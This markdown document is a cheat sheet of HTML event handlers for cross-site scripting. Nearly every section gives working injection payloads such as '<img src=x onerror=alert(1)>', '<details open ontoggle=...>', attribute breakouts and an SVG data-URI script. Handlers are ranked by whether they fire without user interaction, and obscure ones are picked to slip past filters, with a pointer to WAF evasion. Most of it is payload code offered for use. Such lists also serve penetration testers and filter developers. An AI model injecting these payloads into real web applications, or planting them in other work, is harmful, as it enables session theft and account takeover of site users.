# HTML Event Handlers — Complete XSS Reference

> A comprehensive reference of every HTML event handler usable for Cross-Site Scripting. Organized by category with browser support, applicable elements, and working XSS payloads.

---

## Legend

| Symbol | Meaning |
|--------|---------|
| ✅ | Fully supported |
| ⚠️ | Partial/limited support |
| ❌ | Not supported / removed |
| 🚀 | Fires without user interaction |
| 👆 | Requires user interaction |
| 💀 | Deprecated / removed from spec |

---

## Table of Contents

- [No-Interaction Handlers](#-no-interaction-handlers-highest-value)
- [Mouse Events](#-mouse-events)
- [Keyboard Events](#-keyboard-events)
- [Focus Events](#-focus-events)
- [Form Events](#-form-events)
- [Window / Document Events](#-window--document-events)
- [Media Events](#-media-events)
- [Drag Events](#-drag-events)
- [Clipboard Events](#-clipboard-events)
- [Animation Events](#-animation-events)
- [Transition Events](#-transition-events)
- [Pointer Events](#-pointer-events)
- [Touch Events](#-touch-events)
- [Scroll Events](#-scroll-events)
- [Print Events](#-print-events)
- [History Events](#-history-events)
- [WebSocket Events](#-websocket-events)
- [Mutation Events (Deprecated)](#-mutation-events-deprecated)
- [IE-Specific Events](#-ie-specific-events)
- [SVG-Specific Events](#-svg-specific-events)
- [Rare & Obscure Handlers](#-rare--obscure-handlers)
- [Handler Cheat Table](#handler-cheat-table)

---

## 🚀 No-Interaction Handlers (Highest Value)

These fire automatically when the page loads or an element is created — no user action required. **Most valuable for XSS.**

### `onload`

Fires when element or page finishes loading.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| `<body>` | ✅ | ✅ | ✅ |
| `<img>` | ✅ | ✅ | ✅ |
| `<script>` | ✅ | ✅ | ✅ |
| `<iframe>` | ✅ | ✅ | ✅ |
| `<svg>` | ✅ | ✅ | ✅ |
| `<link>` | ✅ | ✅ | ✅ |
| `<object>` | ✅ | ✅ | ✅ |

```html
<body onload=alert(1)>
<img src=1.jpg onload=alert(1)>
<svg onload=alert(1)>
<iframe src=/ onload=alert(1)></iframe>
<script src=/ onload=alert(1)></script>
<link rel=stylesheet href=/ onload=alert(1)>
```

---

### `onerror`

Fires when element fails to load. **Most commonly used XSS vector.**

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| `<img>` | ✅ | ✅ | ✅ |
| `<script>` | ✅ | ✅ | ✅ |
| `<video>` | ✅ | ✅ | ✅ |
| `<audio>` | ✅ | ✅ | ✅ |
| `<object>` | ✅ | ✅ | ✅ |
| `<link>` | ✅ | ✅ | ⚠️ |
| `<body>` | ✅ | ✅ | ✅ |

```html
<img src=x onerror=alert(1)>
<script src=x onerror=alert(1)></script>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<object data=x onerror=alert(1)>
<link rel=stylesheet href=x onerror=alert(1)>
```

---

### `ontoggle` (HTML5)

Fires when `<details>` element is opened or closed. When `open` attribute is present, fires immediately on page load.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| `<details>` | ✅ | ✅ | ✅ |

```html
<!-- Fires on page load (no interaction needed due to 'open') -->
<details open ontoggle=alert(1)>

<!-- Fires on user click -->
<details ontoggle=alert(1)><summary>Click me</summary></details>

<!-- Without spaces -->
<details/open/ontoggle=alert(1)>

<!-- Minified -->
<details open ontoggle=alert`1`>
```

---

### `onfocus` + `autofocus`

When `autofocus` attribute is present, the element receives focus automatically on page load, triggering `onfocus`.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| `<input>` | ✅ | ✅ | ✅ |
| `<textarea>` | ✅ | ✅ | ✅ |
| `<select>` | ✅ | ✅ | ✅ |
| `<button>` | ✅ | ✅ | ✅ |
| `<a>` (tabindex) | ✅ | ✅ | ✅ |

```html
<input onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus></textarea>
<select onfocus=alert(1) autofocus></select>
<button onfocus=alert(1) autofocus>X</button>

<!-- Any element with tabindex -->
<div tabindex=1 onfocus=alert(1) autofocus></div>
<x tabindex=1 onfocus=alert(1) autofocus></x>
```

---

### `onanimationstart`

Fires immediately when a CSS animation begins. Requires a CSS animation to be defined.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| Any (with animation) | ✅ | ✅ | ✅ |

```html
<style>@keyframes x{}</style>
<div style="animation-name:x" onanimationstart=alert(1)></div>

<!-- All in one -->
<div style="animation:x 1s" onanimationstart=alert(1)></div>

<!-- Compact version without style tag -->
<x style="animation:a 1s" onanimationstart=alert(1)></x>
```

---

### `onanimationiteration`

Fires each time a CSS animation repeats (requires `animation-iteration-count > 1`).

```html
<style>@keyframes x{from{opacity:1}to{opacity:0}}</style>
<div style="animation-name:x;animation-duration:0.001s;animation-iteration-count:infinite" 
     onanimationiteration=alert(1)></div>
```

---

### `onpageshow`

Fires when page is shown, including when navigated via back/forward cache.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| `<body>` | ✅ | ✅ | ✅ |

```html
<body onpageshow=alert(1)>
```

---

### `onbeforescriptexecute` (Legacy Firefox)

Fires before a `<script>` executes (Firefox legacy only).

```html
<!-- Firefox only, legacy -->
<script onbeforescriptexecute=alert(1) src=x></script>
```

---

## 🖱️ Mouse Events

These require mouse interaction from the user, making them useful for social engineering or situations where `autofocus` doesn't work.

### `onclick`

Fires on mouse click.

```html
<div onclick=alert(1)>Click me</div>
<button onclick=alert(1)>Submit</button>
<a href=# onclick=alert(1)>Link</a>
<span onclick=alert(1)>Text</span>
```

---

### `ondblclick`

Fires on double-click.

```html
<div ondblclick=alert(1)>Double-click me</div>
```

---

### `onmouseover`

Fires when mouse cursor enters an element. **Very common in XSS because it requires minimal interaction.**

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| All HTML elements | ✅ | ✅ | ✅ |

```html
<div onmouseover=alert(1)>Hover me</div>
<img src=valid.jpg onmouseover=alert(1)>
<a href=# onmouseover=alert(1)>hover</a>
<x onmouseover=alert(1)>hover</x>

<!-- Without spaces -->
<x/onmouseover=alert(1)>hover</x>

<!-- Breaking out of attribute -->
" onmouseover="alert(1)
```

---

### `onmouseout`

Fires when mouse cursor leaves an element.

```html
<div onmouseout=alert(1)>Enter then leave</div>
```

---

### `onmousedown`

Fires when mouse button is pressed down.

```html
<div onmousedown=alert(1)>Press mouse button</div>
```

---

### `onmouseup`

Fires when mouse button is released.

```html
<div onmouseup=alert(1)>Release mouse button</div>
```

---

### `onmousemove`

Fires continuously as mouse moves over element. Annoying — fires very frequently.

```html
<div style="width:100%;height:100px" onmousemove=alert(1)>Move mouse here</div>
```

---

### `onmouseenter`

Like `onmouseover` but doesn't bubble to child elements.

```html
<div onmouseenter=alert(1)>Hover (non-bubbling)</div>
```

---

### `onmouseleave`

Like `onmouseout` but doesn't bubble.

```html
<div onmouseleave=alert(1)>Leave (non-bubbling)</div>
```

---

### `oncontextmenu`

Fires when user right-clicks to open context menu.

```html
<div oncontextmenu=alert(1)>Right-click me</div>
<body oncontextmenu=alert(1)>
```

---

### `onwheel`

Fires when mouse wheel is scrolled over element.

| Element | Chrome | Firefox | Safari |
|---------|--------|---------|--------|
| All | ✅ | ✅ | ✅ |

```html
<div style="overflow:scroll;height:100px" onwheel=alert(1)>
  <p>Scroll over me</p><p>More content</p><p>More</p>
</div>
```

---

### `onauxclick`

Fires on non-primary mouse button click (middle-click, etc).

```html
<div onauxclick=alert(1)>Middle-click me</div>
```

---

## ⌨️ Keyboard Events

Require keyboard interaction from the user.

### `onkeydown`

Fires when key is pressed down.

```html
<input onkeydown=alert(1)>
<div tabindex=1 onkeydown=alert(1)>Press any key</div>
<body onkeydown=alert(1)>
```

---

### `onkeyup`

Fires when key is released.

```html
<input onkeyup=alert(1)>
<body onkeyup=alert(1)>
```

---

### `onkeypress` 💀

Deprecated. Fires on keydown for character-producing keys.

```html
<input onkeypress=alert(1)>
```

---

## 🔵 Focus Events

### `onfocus`

Fires when element receives focus (user clicks or tabs to it).

```html
<input onfocus=alert(1)>
<input onfocus=alert(1) autofocus>  <!-- No interaction! -->
<a href=# onfocus=alert(1)>link</a>
<select onfocus=alert(1) autofocus></select>
```

---

### `onblur`

Fires when element loses focus.

```html
<!-- Trick: create two autofocus elements; first loses focus to second -->
<input onblur=alert(1) autofocus><input autofocus>
<select onblur=alert(1) autofocus><option>A</option></select><input autofocus>
```

---

### `onfocusin`

Like `onfocus` but bubbles up the DOM.

```html
<div onfocusin=alert(1)><input autofocus></div>
```

---

### `onfocusout`

Like `onblur` but bubbles up.

```html
<div onfocusout=alert(1)><input autofocus></div><input autofocus>
```

---

## 📋 Form Events

### `onsubmit`

Fires when form is submitted.

```html
<form onsubmit=alert(1)><input type=submit value=Submit></form>
<form onsubmit="alert(1);return false"><input type=submit></form>
```

---

### `onreset`

Fires when form is reset.

```html
<form onreset=alert(1)><input type=reset value=Reset></form>
```

---

### `oninput`

Fires when value of `<input>`, `<select>`, or `<textarea>` changes.

```html
<input oninput=alert(1)>
<textarea oninput=alert(1)></textarea>
<select oninput=alert(1)><option>A</option><option>B</option></select>
```

---

### `onchange`

Fires when element loses focus and value has changed.

```html
<input onchange=alert(1)>
<select onchange=alert(1)><option>A</option><option>B</option></select>
<input type=color onchange=alert(1)>
<input type=file onchange=alert(1)>
<input type=range onchange=alert(1)>
```

---

### `oninvalid`

Fires when form element fails validation.

```html
<form><input type=email oninvalid=alert(1) required><input type=submit></form>
```

---

### `onselect`

Fires when text inside an input/textarea is selected.

```html
<input value="select this text" onselect=alert(1)>
<textarea onselect=alert(1)>select this</textarea>
```

---

### `onsearch`

Fires on `<input type=search>` when user initiates search.

```html
<input type=search onsearch=alert(1)>
```

---

### `onformdata`

Fires when form data is constructed (modern browsers).

```html
<form onformdata=alert(1)><input type=submit></form>
```

---

## 🪟 Window / Document Events

### `onscroll`

Fires when element or window is scrolled.

```html
<body onscroll=alert(1)>
<div style="overflow:scroll;height:100px" onscroll=alert(1)>
  <div style="height:500px"></div>
</div>
```

---

### `onresize`

Fires when browser window is resized.

```html
<body onresize=alert(1)>
```

Trigger via: resize the browser window, or via JavaScript: `window.resizeTo(100,100)`.

---

### `onhashchange`

Fires when the URL hash changes.

```html
<body onhashchange=alert(1)>
<!-- Trigger: navigate to page#anything -->
<!-- Or: location.hash='xss' in JS -->
```

---

### `onpopstate`

Fires when active history entry changes (back/forward navigation).

```html
<body onpopstate=alert(1)>
```

---

### `onstorage`

Fires when `localStorage` or `sessionStorage` changes (in other tabs).

```html
<body onstorage=alert(1)>
```

---

### `onoffline` / `ononline`

Fires when browser goes offline/online.

```html
<body onoffline=alert(1)>
<body ononline=alert(1)>
```

---

### `onbeforeunload`

Fires before the page is unloaded (navigate away, close tab).

```html
<body onbeforeunload=alert(1)>
```

---

### `onunload`

Fires when page is unloaded.

```html
<body onunload=alert(1)>
```

---

### `onmessage`

Fires when a `postMessage` is received. Useful in postMessage DOM XSS.

```html
<body onmessage=alert(event.data)>
<!-- Trigger from another page: window.postMessage('XSS','*') -->
```

---

### `onpagehide`

Fires when page is hidden (navigation, tab switch with bfcache).

```html
<body onpagehide=alert(1)>
```

---

### `onvisibilitychange`

Fires when tab visibility changes (switch tabs).

```html
<body onvisibilitychange=alert(1)>
```

---

## 🎵 Media Events

These fire on `<video>`, `<audio>`, and related elements.

### `onplay` / `onplaying`

```html
<video autoplay onplay=alert(1)><source src=valid.mp4></video>
<audio autoplay onplay=alert(1)><source src=valid.mp3></audio>

<!-- With invalid src — fires onplaying differently -->
<video controls onplaying=alert(1)><source src=valid.mp4></video>
```

---

### `onpause`

```html
<video controls onpause=alert(1)><source src=valid.mp4></video>
```

---

### `onended`

```html
<video onended=alert(1)><source src=0s-video.mp4></video>
```

---

### `oncanplay` / `oncanplaythrough`

Fires when enough data is available to start playback.

```html
<video oncanplay=alert(1)><source src=valid.mp4></video>
<audio oncanplaythrough=alert(1)><source src=valid.mp3></audio>
```

---

### `ontimeupdate`

Fires repeatedly as media plays (every 250ms or so).

```html
<video ontimeupdate=alert(1) autoplay><source src=valid.mp4></video>
```

---

### `onvolumechange`

```html
<video controls onvolumechange=alert(1)><source src=valid.mp4></video>
```

---

### `onratechange`

```html
<video controls onratechange=alert(1)><source src=valid.mp4></video>
```

---

### `onstalled` / `onwaiting` / `onsuspend`

Fire on network/buffer issues.

```html
<video onstalled=alert(1)><source src=x></video>
<video onwaiting=alert(1) autoplay><source src=extremely-large-file.mp4></video>
```

---

### `onloadeddata` / `onloadedmetadata`

```html
<video onloadeddata=alert(1)><source src=valid.mp4></video>
<video onloadedmetadata=alert(1)><source src=valid.mp4></video>
```

---

### `ondurationchange`

```html
<video ondurationchange=alert(1)><source src=valid.mp4></video>
```

---

### `onemptied`

Fires when media src is reset.

```html
<video onemptied=alert(1)><source src=valid.mp4></video>
```

---

### `onstart` / `onfinish` (Marquee — Deprecated)

```html
<marquee onstart=alert(1)>text</marquee>
<marquee loop=1 onfinish=alert(1)>text</marquee>
<marquee onbounce=alert(1) behavior=alternate>text</marquee>
```

---

## 🎯 Drag Events

Require user to drag an element.

### `ondragstart`

```html
<div draggable=true ondragstart=alert(1)>Drag me</div>
```

---

### `ondragenter` / `ondragover` / `ondragleave` / `ondrop`

```html
<div ondragover="alert(1)" ondrop="alert(1)">Drop zone</div>
```

---

### `ondrag`

```html
<div draggable=true ondrag=alert(1)>Drag me</div>
```

---

### `ondragend`

```html
<div draggable=true ondragend=alert(1)>Drag me then release</div>
```

---

## 📋 Clipboard Events

Require copy/cut/paste action.

### `oncopy`

```html
<input oncopy=alert(1) value="Copy this text">
<div oncopy=alert(1)>Copy this text</div>
<body oncopy=alert(1)>
```

---

### `oncut`

```html
<input oncut=alert(1) value="Cut this">
```

---

### `onpaste`

```html
<input onpaste=alert(1)>
<div onpaste=alert(1) contenteditable=true>Paste here</div>
```

---

## 🎨 Animation Events

CSS animation events fire when animations start, iterate, or end.

### `onanimationstart`

```html
<style>@keyframes x{from{left:0}to{left:1px}}</style>
<div style="position:relative;animation:x 1s" onanimationstart=alert(1)></div>
```

---

### `onanimationend`

```html
<style>@keyframes x{from{opacity:1}to{opacity:0}}</style>
<div style="animation:x 0.001s" onanimationend=alert(1)></div>
```

---

### `onanimationiteration`

```html
<style>@keyframes x{from{opacity:1}to{opacity:0}}</style>
<div style="animation:x 0.001s infinite" onanimationiteration=alert(1)></div>
```

---

### `onanimationcancel`

Fires when animation is aborted.

```html
<style>@keyframes x{from{opacity:1}to{opacity:0}}</style>
<div style="animation:x 1s" id=d onanimationcancel=alert(1)></div>
<script>setTimeout(()=>document.getElementById('d').style.animation='none',100)</script>
```

---

## 🌊 Transition Events

Fire on CSS transition start/end.

### `ontransitionend`

```html
<div style="transition:opacity 0.001s" ontransitionend=alert(1) onmouseover="this.style.opacity=0">hover</div>
```

---

### `ontransitionstart`

```html
<div style="transition:opacity 0.5s" ontransitionstart=alert(1) onmouseover="this.style.opacity=0">hover</div>
```

---

### `ontransitionrun`

```html
<div style="transition:opacity 0.5s" ontransitionrun=alert(1) onmouseover="this.style.opacity=0">hover</div>
```

---

### `ontransitioncancel`

```html
<div style="transition:opacity 2s" id=e ontransitioncancel=alert(1) onmouseover="this.style.opacity=0"></div>
<script>setTimeout(()=>document.getElementById('e').style.transition='none',100)</script>
```

---

## 👆 Pointer Events

More abstract than mouse events — work with mouse, touch, and pen input.

### `onpointerover`

```html
<div onpointerover=alert(1)>Hover (pointer)</div>
```

---

### `onpointerenter`

```html
<div onpointerenter=alert(1)>Enter (pointer)</div>
```

---

### `onpointerdown`

```html
<div onpointerdown=alert(1)>Press (pointer)</div>
```

---

### `onpointerup`

```html
<div onpointerup=alert(1)>Release (pointer)</div>
```

---

### `onpointermove`

```html
<div onpointermove=alert(1)>Move pointer over me</div>
```

---

### `onpointerout`

```html
<div onpointerout=alert(1)>Leave (pointer)</div>
```

---

### `onpointerleave`

```html
<div onpointerleave=alert(1)>Leave non-bubbling (pointer)</div>
```

---

### `onpointercancel`

```html
<div onpointercancel=alert(1)>Pointer cancel</div>
```

---

### `ongotpointercapture` / `onlostpointercapture`

```html
<div ongotpointercapture=alert(1)>Click (pointer capture)</div>
```

---

## 📱 Touch Events

Mobile-specific. Fire on touch screens.

### `ontouchstart`

```html
<div ontouchstart=alert(1)>Touch start</div>
```

---

### `ontouchend`

```html
<div ontouchend=alert(1)>Touch end</div>
```

---

### `ontouchmove`

```html
<div ontouchmove=alert(1)>Touch move</div>
```

---

### `ontouchcancel`

```html
<div ontouchcancel=alert(1)>Touch cancel</div>
```

---

## 🖨️ Print Events

### `onbeforeprint` / `onafterprint`

```html
<body onbeforeprint=alert(1)>
<body onafterprint=alert(1)>
```

Trigger: Ctrl+P (open print dialog).

---

## 📜 History Events

### `onpopstate`

```html
<body onpopstate=alert(1)>
```

Trigger: browser back/forward navigation.

---

### `onhashchange`

```html
<body onhashchange=alert(1)>
```

Trigger: change URL hash.

---

## 🔌 WebSocket Events

These appear in code, not HTML attributes typically:

```javascript
// If attacker can inject into JS that uses WebSocket:
ws.onmessage = function(e) { eval(e.data); }
// Attacker sends: alert(1) via WebSocket
```

---

## ⚠️ Mutation Events (Deprecated)

These were removed from modern browsers but may work in legacy environments (IE, old Firefox).

### `onDOMContentLoaded`

```html
<body onDOMContentLoaded=alert(1)>
```

---

### `onDOMSubtreeModified` 💀

```html
<div onDOMSubtreeModified=alert(1)><span>change me</span></div>
```

---

### `onDOMAttrModified` 💀

```html
<div onDOMAttrModified=alert(1)>change attribute</div>
```

---

### `onDOMNodeInserted` 💀

```html
<div onDOMNodeInserted=alert(1)></div>
```

---

## 🟦 IE-Specific Events

Internet Explorer had many proprietary event handlers — relevant for very old internal applications.

### `onactivate`

```html
<div id=x tabindex=1 onactivate=alert(1)></div>
<!-- IE only — fires when element receives focus -->
```

---

### `onbeforeactivate`

```html
<div tabindex=1 onbeforeactivate=alert(1)></div>
```

---

### `onreadystatechange`

```html
<xml onreadystatechange=alert(1)></xml>
<!-- IE only -->
<object onreadystatechange=alert(1)></object>
```

---

### `onpropertychange`

```html
<input onpropertychange=alert(1)>
<!-- IE only — fires on property changes -->
```

---

### `onbeforecopy` / `onbeforecut` / `onbeforepaste`

```html
<div onbeforecopy=alert(1)>Copy me (IE)</div>
```

---

### `onlosecapture`

```html
<div onlosecapture=alert(1)></div>
<!-- IE only -->
```

---

### `onstop`

```html
<body onstop=alert(1)>
<!-- IE only — fires when user clicks Stop -->
```

---

### `onselectionchange`

```html
<body onselectionchange=alert(1)>
<!-- IE only — fires when selection changes -->
```

---

## ⬡ SVG-Specific Events

SVG elements support all standard HTML events plus some SVG-specific ones:

### `onbegin` / `onend` (SVG Animation)

```html
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><animate onend=alert(1) attributeName=x dur=0.001s>
<svg><set onbegin=alert(1) attributeName=x dur=0.001s>
```

---

### `onrepeat` (SVG Animation)

```html
<svg><animate onrepeat=alert(1) attributeName=x dur=0.001s repeatCount=2>
```

---

### SVG + `onload`

```html
<svg onload=alert(1)>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
```

---

### SVG `<use>` Injection

```html
<svg><use href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x">
```

---

## 🔮 Rare & Obscure Handlers

Lesser-known event handlers that bypass filters focused on common ones:

### `oncuechange`

Fires on `<track>` element when text track cue changes.

```html
<video controls>
  <source src=valid.mp4>
  <track kind=subtitles oncuechange=alert(1)>
</video>
```

---

### `onloadstart`

Fires when media loading starts.

```html
<video onloadstart=alert(1)><source src=valid.mp4></video>
```

---

### `onprogress`

Fires as media data is being downloaded.

```html
<video onprogress=alert(1)><source src=valid.mp4></video>
```

---

### `onloadend`

Fires when fetch/XHR operation completes.

```html
<!-- In JS context: -->
var r = new FileReader();
r.onloadend = function() { alert(1) };
```

---

### `onshow` (menu element — removed)

```html
<!-- Was: <div contextmenu=m onshow=alert(1)><menu id=m type=context></menu> -->
<!-- Removed from spec but may work in old Firefox -->
```

---

### `oninput` on `contenteditable`

```html
<div contenteditable=true oninput=alert(1)>Type here</div>
```

---

### `onsecuritypolicyviolation`

Fires when a CSP violation occurs — interesting for CSP research.

```html
<body onsecuritypolicyviolation=alert(1)>
<script>eval('x')</script><!-- Triggers CSP violation if eval is blocked -->
```

---

### `onbeforematch`

New in Chrome — fires before a hidden section is revealed via find-in-page.

```html
<div hidden onbeforematch=alert(1)>hidden content</div>
```

---

### `onslotchange`

Fires on `<slot>` elements inside Shadow DOM.

```html
<template>
  <slot onslotchange=alert(1)></slot>
</template>
```

---

### `oncontentvisibilityautostatechange`

Chrome-specific. Fires when `content-visibility: auto` element changes visibility state.

```html
<div style="content-visibility:auto" oncontentvisibilityautostatechange=alert(1)>content</div>
```

---

## Handler Cheat Table

Quick reference — 60+ handlers at a glance:

| Handler | Interaction | Best Element | Notes |
|---------|-------------|-------------|-------|
| `onload` | 🚀 Auto | `<svg>`, `<img>`, `<body>` | Most reliable |
| `onerror` | 🚀 Auto | `<img src=x>` | Most common |
| `ontoggle` | 🚀 Auto | `<details open>` | HTML5 |
| `onfocus`+autofocus | 🚀 Auto | `<input>` | No click needed |
| `onanimationstart` | 🚀 Auto | Any (with CSS) | Requires `@keyframes` |
| `onpageshow` | 🚀 Auto | `<body>` | Page load |
| `onclick` | 👆 Click | Any | Universal |
| `ondblclick` | 👆 2x Click | Any | Less common |
| `onmouseover` | 👆 Hover | Any | Very common |
| `onmouseout` | 👆 Leave | Any | |
| `onmousedown` | 👆 Press | Any | |
| `onmouseup` | 👆 Release | Any | |
| `onmousemove` | 👆 Move | Any | Frequent events |
| `onmouseenter` | 👆 Hover | Any | Non-bubbling |
| `onmouseleave` | 👆 Leave | Any | Non-bubbling |
| `oncontextmenu` | 👆 Right-click | Any | |
| `onwheel` | 👆 Scroll | Any | |
| `onauxclick` | 👆 Mid-click | Any | |
| `onkeydown` | 👆 Key press | Input/body | |
| `onkeyup` | 👆 Key release | Input/body | |
| `onkeypress` | 👆 Key press | Input/body | 💀 Deprecated |
| `onfocus` | 👆 Focus | Form elements | |
| `onblur` | 👆 Unfocus | Form elements | |
| `onfocusin` | 👆 Focus | Any | Bubbles |
| `onfocusout` | 👆 Unfocus | Any | Bubbles |
| `onsubmit` | 👆 Submit | `<form>` | |
| `onreset` | 👆 Reset | `<form>` | |
| `oninput` | 👆 Type | Input/textarea | |
| `onchange` | 👆 Change | Input/select | |
| `oninvalid` | 👆 Submit | Input (required) | |
| `onselect` | 👆 Select text | Input/textarea | |
| `onscroll` | 👆 Scroll | Any/body | |
| `onresize` | 👆 Resize | `<body>` | |
| `onhashchange` | 👆 Hash change | `<body>` | |
| `oncopy` | 👆 Copy | Any/body | |
| `oncut` | 👆 Cut | Input | |
| `onpaste` | 👆 Paste | Input | |
| `ondragstart` | 👆 Drag | `draggable=true` | |
| `ondragover` | 👆 Drag over | Drop zone | |
| `ondrop` | 👆 Drop | Drop zone | |
| `onplay` | 👆 Play | `<video>/<audio>` | |
| `onended` | 🚀 Auto | Short media | |
| `oncanplay` | 🚀 Auto | Media elements | |
| `onloadeddata` | 🚀 Auto | Media elements | |
| `onanimationend` | 🚀 Auto | Any (with anim) | Fast with 0.001s |
| `onanimationiteration` | 🚀 Auto | Any (infinite) | |
| `ontransitionend` | 👆 Hover | Any (with CSS transition) | |
| `onpointerover` | 👆 Hover | Any | Pointer API |
| `onpointerdown` | 👆 Press | Any | Pointer API |
| `onpointerup` | 👆 Release | Any | Pointer API |
| `ontouchstart` | 👆 Touch | Any | Mobile |
| `ontouchend` | 👆 Touch | Any | Mobile |
| `onbeforeprint` | 👆 Print | `<body>` | Ctrl+P |
| `onpopstate` | 👆 Navigate | `<body>` | Back/forward |
| `onmessage` | 🚀 Auto* | `<body>` | postMessage |
| `onstorage` | 🚀 Auto* | `<body>` | Other tab |
| `onoffline` | 🚀 Auto* | `<body>` | Network change |
| `ononline` | 🚀 Auto* | `<body>` | Network change |
| `onbeforematch` | 🚀 Auto* | Hidden elements | Find-in-page |
| `onbegin` (SVG) | 🚀 Auto | SVG animate | SVG-specific |
| `onreadystatechange` | 🚀 Auto | `<xml>` (IE) | IE only |
| `onactivate` | 🚀 Auto | Any (IE) | IE only |
| `onpropertychange` | 🚀 Auto | Input (IE) | IE only |
| `onmarqueestart` | 🚀 Auto | `<marquee>` | Deprecated |
| `onsecuritypolicyviolation` | 🚀 Auto | `<body>` | CSP trigger |

---

*See [README.md](../README.md) for full XSS reference | [waf-bypass.md](waf-bypass.md) for WAF evasion*
